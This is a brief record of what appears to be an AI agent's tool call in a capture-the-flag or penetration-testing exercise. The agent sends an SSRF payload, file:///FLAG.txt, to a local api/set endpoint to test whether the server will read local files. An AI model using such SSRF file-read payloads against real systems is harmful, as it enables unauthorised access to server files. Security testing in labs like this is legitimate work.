# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"验证 api/set 接受文件 URL 形式的 SSRF：file:///FLAG.txt，观察 flask_api 抓取时是否读取本地文件","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"query":{"url":"file:///FLAG.txt"},"url":"http://127.0.0.1:32887/api/set"},"identifier":"ssrf_file_flag"}
```

